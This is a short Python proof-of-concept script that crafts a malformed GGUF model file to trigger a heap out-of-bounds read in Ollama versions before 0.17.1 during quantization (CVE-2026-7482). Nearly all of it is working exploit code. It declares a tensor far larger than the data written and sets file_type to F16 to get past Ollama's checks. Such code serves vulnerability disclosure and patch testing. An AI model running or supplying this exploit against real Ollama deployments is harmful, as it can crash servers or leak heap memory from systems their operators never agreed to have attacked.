#!/usr/bin/env python3
"""Build a GGUF whose declared tensor size far exceeds the actual data.

Ollama < 0.17.1 quantizes it and reads past the heap buffer (CVE-2026-7482).

Key field: general.file_type MUST be 1 (F16). The F32 value 0 is treated as
"unknown" by Ollama's FileType() because of its `if u64 > 0` guard, and the
quantize path then refuses with "only supported for F16 and F32 models".

Usage:
  python3 mk_gguf.py [out.gguf] [N]
    N = first dim; declared bytes = N*2*2 (F16). N=4096 -> 16KB, N=65536 -> 256KB
"""
import struct
import sys

ALIGN = 32
ARCH = "test"


def s(x):
    b = x.encode()
    return struct.pack("<Q", len(b)) + b


def kv_str(k, v):
    return s(k) + struct.pack("<I", 8) + s(v)


def kv_u32(k, v):
    return s(k) + struct.pack("<I", 4) + struct.pack("<I", v)


def kv_u64(k, v):
    return s(k) + struct.pack("<I", 10) + struct.pack("<Q", v)


def build(path, n=4096, data_len=32, name="blk.0.attn_q.weight"):
    kvs = [
        kv_str("general.architecture", ARCH),
        kv_u32("general.file_type", 1),          # 1 = F16; 0 (F32) is rejected
        kv_u64(ARCH + ".block_count", 1),
        kv_u64(ARCH + ".attention.head_count", 1),
        kv_u64(ARCH + ".attention.head_count_kv", 1),
        kv_u64(ARCH + ".attention.layer_norm_rms_epsilon", 0),
        kv_u64(ARCH + ".embedding_length", 512),
        kv_u64(ARCH + ".context_length", 2048),
        kv_u64(ARCH + ".feed_forward_length", 512),
    ]
    out = b"GGUF" + struct.pack("<I", 3)
    out += struct.pack("<Q", 1)                 # tensor_count
    out += struct.pack("<Q", len(kvs))          # kv_count
    for kv in kvs:
        out += kv
    out += s(name)
    out += struct.pack("<I", 2)                 # n_dims
    out += struct.pack("<Q", n) + struct.pack("<Q", 2)
    out += struct.pack("<I", 1)                 # ggml type 1 = F16
    out += struct.pack("<Q", 0)                 # offset
    pad = (ALIGN - (len(out) % ALIGN)) % ALIGN
    out += b"\x00" * pad
    out += b"\x41" * data_len                   # only data_len real bytes
    open(path, "wb").write(out)
    declared = n * 2 * 2
    print(f"wrote {path}: file={len(out)}B declared={declared}B short={declared - data_len}B "
          f"dims=[{n},2] kvs={len(kvs)}")


if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else "evil.gguf"
    n = int(sys.argv[2]) if len(sys.argv) > 2 else 4096
    build(out, n)
